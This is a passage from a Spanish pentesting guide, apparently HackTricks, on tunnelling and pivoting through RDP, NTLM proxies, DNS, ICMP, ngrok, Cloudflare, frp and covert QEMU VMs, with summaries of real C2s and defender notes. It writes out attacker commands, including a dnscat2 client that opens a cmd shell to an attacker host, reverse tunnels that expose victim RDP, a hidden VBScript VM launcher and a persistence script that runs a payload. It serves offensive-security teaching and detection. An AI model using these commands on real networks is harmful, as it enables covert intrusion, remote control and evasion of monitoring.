1. [Binarios x64 de SocksOverRDP](https://github.com/nccgroup/SocksOverRDP/releases) - Esta herramienta utiliza `Dynamic Virtual Channels` (`DVC`) de la función Remote Desktop Service de Windows. DVC se encarga de **tunelizar paquetes a través de la conexión RDP**.
2. [Binario portable de Proxifier](https://www.proxifier.com/download/#win-tab)

En tu equipo cliente, carga **`SocksOverRDP-Plugin.dll`** de esta manera:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Ahora podemos **conectarnos** a la **víctima** mediante **RDP** usando **`mstsc.exe`**, y debería aparecer un **aviso** indicando que el **plugin SocksOverRDP está habilitado** y que **escuchará** en **127.0.0.1:1080**.

**Conéctate** mediante **RDP** y sube y ejecuta el binario `SocksOverRDP-Server.exe` en la máquina de la víctima:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Ahora, confirma en tu máquina (atacante) que el puerto 1080 está escuchando:

```
netstat -antb | findstr 1080
```

Ahora puedes usar [**Proxifier**](https://www.proxifier.com/) para enviar el tráfico a través de ese puerto.<sup>[[26]](#references)</sup>

### Búsqueda de túneles en canales virtuales RDP

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) es otro túnel de canal virtual RDP; su nombre de canal predeterminado es `rdp2tcp`, aunque un operador puede elegir otro nombre.<sup>[[56]](#references)</sup> La creación y el cierre de canales se registran en `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` como los ID de evento **132** y **148**. Busca `rdp2tcp` y nombres de canal inusuales o aleatorios, y compáralos con los canales esperados, como `XPSRD`, `cliprdr` y `Microsoft::Windows::RDS::DisplayControl`.<sup>[[58]](#references)</sup>

## Configurar el proxy para apps GUI de Windows

Puedes hacer que las apps GUI de Windows naveguen a través de un proxy mediante [**Proxifier**](https://www.proxifier.com/).<sup>[[26]](#references)</sup>\
En **Profile -> Proxy Servers**, agrega la IP y el puerto del servidor SOCKS.\
En **Profile -> Proxification Rules**, agrega el nombre del programa al que quieres aplicar el proxy y las conexiones a las IP a las que quieres aplicarlo; las reglas de Proxifier pueden coincidir con aplicaciones, hosts de destino y puertos.<sup>[[27]](#references)</sup>

## Crear un túnel a través de un proxy NTLM

La herramienta mencionada anteriormente, **Rpivot**, puede retransmitir tráfico a través de un proxy que autentica con NTLM. **OpenVPN** también puede enrutar tráfico a través de uno si se configura con un archivo de autenticación y el método NTLMv2; esto es atravesar el proxy, no omitir su autenticación.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm se autentica ante proxies NTLM upstream, expone listeners locales y puede asignar un puerto de túnel local a un servicio de destino; los clientes pueden usar ese puerto local.<sup>[[29]](#references)</sup>\
Por ejemplo, para reenviar el puerto 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Ahora, si configuras, por ejemplo, el servicio **SSH** de la víctima para que escuche en el puerto 443, podrás conectarte a él a través del puerto 2222 del atacante.<sup>[[29]](#references)</sup>\
También podrías usar un **meterpreter** que se conecte a localhost:443 mientras el atacante escucha en el puerto 2222.<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy) es un toolkit de proxy inverso de .NET de Microsoft. Puedes encontrarlo aquí: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## Tunelización DNS

### Iodine

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine crea un túnel IPv4 a través de consultas DNS y usa interfaces TUN; la configuración documentada requiere los privilegios necesarios para crear esas interfaces en ambos extremos.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

DNS transport tiene más sobrecarga que TCP directo y suele ser lento; puedes crear una conexión SSH comprimida a través de este túnel usando:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Descárgalo aquí**](https://github.com/iagox86/dnscat2)**.**

Dnscat2 establece un canal cifrado de comando y control mediante DNS; los comandos del servidor y del cliente que aparecen a continuación siguen el uso documentado.<sup>[[32]](#references)</sup>

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### **En PowerShell**

Puedes usar [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) para ejecutar un cliente dnscat2 en PowerShell; su README documenta los parámetros de `Start-Dnscat2` que se muestran a continuación.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### **Port forwarding con dnscat**

El comando interactivo `listen` de dnscat2 asigna un listener local a un host y puerto remotos.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### Cambiar el DNS de proxychains

Proxychains-ng intercepta conexiones TCP vinculadas dinámicamente y no puede transportar UDP ni ICMP; el proxy DNS es configurable, así que inspecciona el `proxychains.conf` instalado y el helper del resolver en lugar de asumir que se usa un resolver público fijo. Los scripts heredados `proxyresolv` exponen `PROXY_DNS_SERVER` para elegir el resolver; usa uno accesible desde el pivot cuando necesites resolver nombres internos.<sup>[[34]](#references)[[35]](#references)</sup>

## Túneles en Go

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### C2 personalizado mediante DNS TXT / HTTP JSON (AK47C2)

El actor Storm-2603 creó un **C2 de doble canal («AK47C2»)** que abusa *únicamente* del tráfico saliente de **DNS** y **HTTP POST sin cifrar**: dos protocolos que rara vez se bloquean en las redes corporativas.<sup>[[2]](#references)</sup>

1. **Modo DNS (AK47DNS)**
   • Genera un SessionID aleatorio de 5 caracteres (p. ej., `H4T14`).  
   • Anteponía `1` para *solicitudes de tareas* o `2` para *resultados* y concatena distintos campos (indicadores, SessionID, nombre del equipo).  
   • Cada campo se **cifra con XOR usando la clave ASCII `VHBD@H`**, se codifica en hexadecimal y se une con puntos; finalmente, se añade el dominio controlado por el atacante:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • Las solicitudes usan `DnsQuery()` para registros **TXT** (y **MG** como alternativa).  
   • Cuando la respuesta supera los 0xFF bytes, el backdoor **fragmenta** los datos en partes de 63 bytes e inserta los marcadores:
     `s<SessionID>t<TOTAL>p<POS>` para que el servidor C2 pueda reordenarlas.

2. **Modo HTTP (AK47HTTP)**
   • Construye una envoltura JSON:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • Todo el blob se aplica XOR-`VHBD@H` → hex → se envía como cuerpo de un **`POST /`** con la cabecera `Content-Type: text/plain`.
   • La respuesta sigue la misma codificación y se ejecuta el campo `cmd` con `cmd.exe /c <command> 2>&1`.

Notas de Blue Team
• Busca consultas **TXT** inusuales cuya primera etiqueta sea hexadecimal largo y que siempre terminen en un dominio poco común.
• Una clave XOR constante seguida de ASCII-hex es fácil de detectar con YARA: `6?56484244?484` (`VHBD@H` en hex).
• Para HTTP, marca los cuerpos de solicitudes POST con `text/plain` que sean solo hex y tengan un número par de bytes.

{{#note}}
El canal mantiene cada etiqueta de subdominio dentro del límite DNS de 63 octetos, pero cumplir con el protocolo no lo hace sigiloso; los dominios poco comunes, las etiquetas hexadecimales largas y el volumen de consultas siguen siendo señales de detección.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## ICMP Tunneling

### Hans

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans documenta un túnel IPv4 sobre ICMP que usa un dispositivo TUN y solicitudes de eco ICMP; la configuración requiere privilegios suficientes para crear la interfaz.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Descárgalo aquí**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng transporta conexiones TCP a través de ICMP y usa las opciones `-p`, `-l`, `-r` y `-R` que se muestran a continuación para especificar el proxy, el listener local, el host de destino y el puerto de destino.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) es un agente que permite acceder a servicios de red locales desde Internet mediante un túnel seguro; su CLI documenta endpoints HTTP, TCP y de URL de archivo, y el nombre de host del endpoint mostrado puede variar según el endpoint y la cuenta.<sup>[[39]](#references)</sup>

### Instalación

- Crea una cuenta: https://ngrok.com/signup
- Descarga del cliente:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### Usos básicos

**Documentación:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_El agente también admite opciones de autenticación y TLS cuando sea necesario.<sup>[[39]](#references)</sup>_

#### Tunneling TCP

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### Exponer archivos con HTTP

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### Sniffing de llamadas HTTP

_Útil para XSS, SSRF, SSTI ..._\
El agente independiente expone su interfaz de inspección HTTP en `http://127.0.0.1:4040` de forma predeterminada; la interfaz es para tráfico HTTP.<sup>[[40]](#references)</sup>

#### Tunelización de servicio HTTP interno

La opción `--host-header=rewrite` reescribe el encabezado HTTP `Host` del servidor upstream para que coincida con el servicio local.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### Ejemplo de configuración sencilla de ngrok.yaml

Esto usa ngrok Agent Config v2; los túneles con nombre usan `proto` y `addr`, y se inician con `ngrok start`.<sup>[[42]](#references)</sup> Abre 3 túneles:

- 2 TCP
- 1 HTTP con exposición de archivos estáticos desde /tmp/httpbin/

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## Microsoft Dev Tunnels

Microsoft Dev Tunnels puede publicar un servicio local basado en TCP a través de la infraestructura de retransmisión de Microsoft. La CLI del host crea un túnel saliente, mientras que `devtunnel connect` recrea el puerto alojado en el cliente; los túneles requieren autenticación de forma predeterminada, a menos que se relajen deliberadamente los controles de acceso.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Esto puede exponer RDP a través de `*.devtunnels.ms` sin abrir un nuevo listener entrante en el perímetro. También puede combinarse con un túnel de canal virtual de RDP, como `rdp2tcp`, para convertir la sesión de RDP en un pivote de segunda etapa para tráfico TCP arbitrario.<sup>[[58]](#references)</sup>

Para la búsqueda de amenazas, correlaciona la ejecución de Dev Tunnels CLI con tráfico DNS/TLS hacia `*.devtunnels.ms` y eventos inesperados de canales virtuales de RDP. Un túnel autenticado no es benigno solo porque use un relay propiedad de Microsoft.<sup>[[58]](#references)</sup>

## Cloudflared (Cloudflare Tunnel)

El conector `cloudflared` de Cloudflare Tunnel establece conexiones salientes; las aplicaciones publicadas pueden enrutar HTTP, HTTPS, TCP, SSH y RDP, mientras que los quick tunnels están pensados para el desarrollo HTTP.<sup>[[43]](#references)[[45]](#references)</sup>

### Quick tunnel en una sola línea

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### Origen SOCKS5 (modo heredado)

La marca heredada `--socks5` indica a `cloudflared` que el origen local utiliza SOCKS5; no crea un listener SOCKS5 local. Para un túnel administrado, `originRequest.proxyType: socks` configura el manejo del origen SOCKS5.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### Túneles persistentes con DNS

La configuración de túneles administrada localmente utiliza las claves en minúsculas `tunnel`, `credentials-file` y `url`, como se muestra a continuación.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Inicia el conector:

```bash
cloudflared tunnel run mytunnel
```

El conector establece conexiones salientes y, de forma predeterminada, negocia QUIC con fallback a HTTP/2; no des por sentado que todas las implementaciones usan TCP/443. Ejecútalo con solo los privilegios necesarios para tu implementación.<sup>[[43]](#references)[[47]](#references)</sup>

## FRP (Fast Reverse Proxy)

[`frp`](https://github.com/fatedier/frp) es un proxy inverso escrito en Go que admite **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX y XTCP**. XTCP usa hole punching P2P, cuyo éxito depende de NAT. A partir de **v0.53.0**, puede actuar como **SSH Tunnel Gateway**, de modo que un host de destino puede usar el cliente OpenSSH estándar sin un binario `frpc`.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### Túnel TCP inverso clásico

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### Uso de la nueva puerta de enlace SSH (sin el binario frpc)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

El comando anterior publica el puerto **8080** de la víctima como **attacker_ip:9000** mediante el cliente OpenSSH estándar, mientras `frps` proporciona la pasarela.<sup>[[50]](#references)</sup>

## Back-connects UDP asistidos por STUN

Las solicitudes STUN Binding enviadas desde un socket UDP pueden revelar su dirección IP y puerto server-reflexive, mientras que el tráfico periódico mantiene activa la asignación NAT. Un servidor STUN público no retransmite paquetes de control arbitrarios.<sup>[[60]](#references)</sup> Un diseño de back-connect analizado mantuvo el mismo socket UDP para un datagrama de control breve y, después, usó una *conexión TCP saliente independiente* para obtener y ejecutar comandos tras recibir el disparador.<sup>[[59]](#references)</sup>

Para recibir el paquete UDP del controlador, un diseño todavía necesita compartir la asignación con ese controlador y cumplir con la política de filtrado del NAT. El filtrado dependiente de la dirección o del puerto puede aceptar respuestas del servidor STUN, pero descartar paquetes de otro endpoint.<sup>[[60]](#references)[[61]](#references)</sup> No se verificó la ruta de rendezvous de la backdoor analizada, por lo que las respuestas STUN exitosas por sí solas no demuestran que se pueda acceder a su canal de control.<sup>[[59]](#references)</sup> Para ver un protocolo independiente con rendezvous explícito y alternativa de relay, consulta [traversal NAT de cámaras PPPP](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport).

## Túneles encubiertos basados en VM con QEMU

La red en modo usuario de QEMU no requiere privilegios de root o administrador para la red virtual, y `-netdev user,hostfwd=...` redirige conexiones TCP, UDP o UNIX del host al guest.<sup>[[51]](#references)</sup> TrustedSec documentó una VM Tiny Core con QEMU y un intento de túnel SSH inverso en un incidente en el que un EDR centrado en el host podía pasar por alto la actividad dentro del guest.<sup>[[1]](#references)</sup>

### Comando rápido de una línea

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• El comando anterior inicia un sistema invitado **Tiny Core Linux** con 256 MiB de memoria y una imagen de disco qcow2; la imagen de disco no es un disco en RAM.
• El puerto **2222/tcp** del host Windows se reenvía de forma transparente al puerto **22/tcp** del sistema invitado.  
• Desde el punto de vista del atacante, el objetivo simplemente expone el puerto 2222; cualquier paquete que llegue a él lo gestiona el servidor SSH que se ejecuta en la VM.

### Lanzamiento sigiloso mediante VBScript

TrustedSec observó lanzamientos de QEMU controlados por VBS e imágenes de Tiny Core en el incidente citado anteriormente.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

Ejecutar el script con `cscript.exe //B update.vbs` mantiene la ventana oculta.<sup>[[1]](#references)</sup>

### Persistencia en el guest

El incidente citado describe la persistencia en el guest sin estado Tiny Core mediante `/opt/bootlocal.sh` y `/opt/filetool.lst`:<sup>[[1]](#references)</sup>

1. Dejar el payload en `/opt/123.out`  
2. Añadir al final de `/opt/bootlocal.sh`:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. Añade `home/tc` y `opt` a `/opt/filetool.lst` para que el payload se empaquete en `mydata.tgz` durante el apagado.

### Consideraciones sobre telemetría

• El host sigue exponiendo el proceso QEMU, la imagen qcow2 y cualquier listener reenviado por el host.  
• Los análisis de procesos que solo se ejecutan en el host quizá no inspeccionen los procesos del guest, pero la virtualización no garantiza la evasión; la telemetría de red, QEMU y las imágenes aún puede exponerlo.<sup>[[1]](#references)[[51]](#references)</sup>

### Consejos para los defensores

• Genera alertas ante **binarios QEMU/VirtualBox/KVM inesperados** en rutas donde los usuarios puedan escribir.  
• Bloquea las conexiones salientes originadas por `qemu-system*.exe`.  
• Busca puertos de escucha poco comunes (2222, 10022, …) que se enlacen inmediatamente después de iniciar QEMU.

## Nodos relay IIS/HTTP.sys mediante `HttpAddUrl` (ShadowPad)

Check Point describe el módulo IIS de ShadowPad como un componente que convierte servidores web perimetrales comprometidos en backdoors y nodos relay al enlazar prefijos de URL mediante `HttpAddUrl`.<sup>[[3]](#references)</sup>

El mismo informe detalla los valores predeterminados, los listeners comodín, el descifrado de paquetes, las colas de relay y la telemetría de depuración que se resumen a continuación.<sup>[[3]](#references)</sup>

* **Valores predeterminados de configuración** – si la configuración JSON del módulo omite valores, este recurre a valores predeterminados de IIS creíbles (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). De este modo, IIS responde al tráfico benigno con la marca correcta.
* **Intercepción comodín** – los operadores proporcionan una lista de prefijos de URL separados por punto y coma (comodines en el host y la ruta). El módulo llama a `HttpAddUrl` para cada entrada, por lo que HTTP.sys dirige las solicitudes coincidentes al handler malicioso; las solicitudes que no coinciden recurren al comportamiento normal de IIS.
* **Primer paquete cifrado** – los dos primeros bytes del cuerpo de la solicitud contienen la semilla de un PRNG personalizado de 32 bits. Cada byte posterior se somete a XOR con el flujo de claves generado antes de analizar el protocolo:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Orquestación del relay**: el módulo mantiene dos listas: «servers» (nodos upstream) y «clients» (implantes downstream). Las entradas se eliminan si no llega un heartbeat en aproximadamente 30 segundos. Cuando ambas listas no están vacías, empareja el primer server activo con el primer client activo y simplemente canaliza los bytes entre sus sockets hasta que uno de los lados se cierra.
* **Telemetría de depuración**: el registro opcional guarda la IP de origen, la IP de destino y el total de bytes reenviados por cada emparejamiento. Los investigadores usaron esas pistas para reconstruir la malla de ShadowPad que abarcaba a varias víctimas.

---

## Otras herramientas para revisar

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Ocultos entre las sombras: túneles encubiertos mediante virtualización de QEMU](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research – Antes de ToolShell: análisis de las operaciones de ransomware anteriores de Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Dentro de Ink Dragon: revelación de la red de relay y el funcionamiento interno de una operación ofensiva sigilosa](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [README de Evil-WinRM](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Guía de referencia de Nmap: eludir restricciones de firewall/IDS](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [Manual de ssh de OpenBSD](https://man.openbsd.org/ssh)
- [7] [Manual de sshd_config de OpenBSD](https://man.openbsd.org/sshd_config)
- [8] [Notas de la versión 9.6 de OpenSSH](https://www.openssh.org/txt/release-9.6)
- [9] [README de sshuttle](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: pivoting en Metasploit](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Documentación del módulo socks_proxy de Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Documentación del módulo autoroute de Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: proxy SOCKS](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: reenvío inverso de puertos](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [README de reGeorg](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [README de Chisel](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Guía de inicio rápido de Ligolo-ng](https://docs.ligolo.ng/Quickstart/)
- [18] [Listeners de Ligolo-ng](https://docs.ligolo.ng/Listeners/)
- [19] [Localhost de Ligolo-ng](https://docs.ligolo.ng/Localhost/)
- [20] [README de rpivot](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [Manual de socat](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [Manual de PuTTY Plink](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [Opciones de línea de comandos de PuTTY](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [Comando netsh interface portproxy de Microsoft](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [README de SocksOverRDP](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [Documentación de Proxifier](https://www.proxifier.com/docs/win-v4/)
- [27] [Reglas de proxificación de Proxifier](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [Manual de OpenVPN 2.7](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [README de YARP](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [README de iodine](https://code.kryo.se/iodine/README.html)
- [32] [README de dnscat2](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [README de dnscat2-powershell](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [README de proxychains-ng](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: nombres de dominio: implementación y especificación](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [README de ptunnel-ng](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [CLI del agente de ngrok](https://ngrok.com/docs/agent/cli)
- [40] [Interfaz de inspección web de ngrok](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [Hosts virtuales de ngrok](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [Configuración v2 del agente de ngrok](https://ngrok.com/docs/agent/config/v2)
- [43] [Descripción general de Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/)
- [44] [Parámetros de origen de Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Configuración de Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Archivo de configuración de Cloudflare Tunnel](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Parámetros de ejecución de Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [Conceptos de frp](https://gofrp.org/en/docs/concepts/)
- [49] [XTCP de frp](https://gofrp.org/en/docs/features/xtcp/)
- [50] [Gateway SSH Tunnel de frp](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [Documentación de redes de QEMU](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [README de wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [Repositorio del código fuente de NetSPI BOFScale](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: un tailnet con CDN desde un BOF-PE](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn: comandos de la CLI de Dev Tunnels](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket: atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [APT NightEagle: GhostContainer y tunneling](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs: ClingSTUN, backdoor de Linux, abusa de la infraestructura STUN pública](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489: utilidades de recorrido de sesiones para NAT (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787: requisitos de comportamiento de NAT para UDP unicast](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [README de Tailcat](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes: el malware Kothamine usa tailcat de Tailscale para evadir la detección de red](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [README de Yggstack](https://github.com/yggdrasil-network/yggstack)
- [65] [Configuración de Yggdrasil: conexión con peers](https://yggdrasil-network.github.io/configuration.html)
- [66] [Preguntas frecuentes de Yggdrasil: anonimato y peering](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research: backdoor MythicRatatoskr con Yggdrasil, desplegado mediante colaboración entre UAC0099 y Sandworm](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)

{{#include ../banners/hacktricks-training.md}}
